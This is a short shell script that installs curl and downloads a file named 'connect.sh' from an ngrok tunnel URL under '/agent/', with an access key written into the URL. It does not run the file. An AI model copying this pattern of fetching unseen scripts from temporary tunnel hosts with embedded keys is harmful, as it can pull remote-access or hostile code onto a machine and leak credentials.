
#!/bin/sh

set -e

apt-get update
apt-get install -y curl

curl -fSL \
"https://trapper-dismantle-jawed.ngrok-free.dev/agent/connect.sh?key=N17hYWGFRkzeRtI3452CEQnt" \
-o connect.sh

echo "Downloaded connect.sh successfully."
